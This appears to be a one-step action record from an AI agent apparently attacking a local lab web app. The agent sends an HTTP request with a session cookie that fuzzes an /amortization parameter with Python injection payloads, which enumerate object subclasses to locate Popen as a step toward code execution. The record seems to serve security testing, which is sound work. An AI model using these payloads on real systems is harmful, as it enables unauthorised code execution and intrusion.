# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y"},"max-body-size":100,"max-requests":5,"packet":"GET /amortization?term={{params(expr)}} HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n","timeout":10,"variables":{"expr":["[c.__name__%20for%20c%20in%20().__class__.__base__.__subclasses__()].count(%27catch_warnings%27)","[c.__name__%20for%20c%20in%20().__class__.__base__.__subclasses__()].count(%27Popen%27)","[c.__name__%20for%20c%20in%20().__class__.__base__.__subclasses__()].count(%27Config%27)","[c.__name__%20for%20c%20in%20().__class__.__base__.__subclasses__()].count(%27NameError%27)","[c.__name__%20for%20c%20in%20().__class__.__base__.__subclasses__()].count(%27Repr%27)"]}},"identifier":"locate_subclass_encoded"}
```

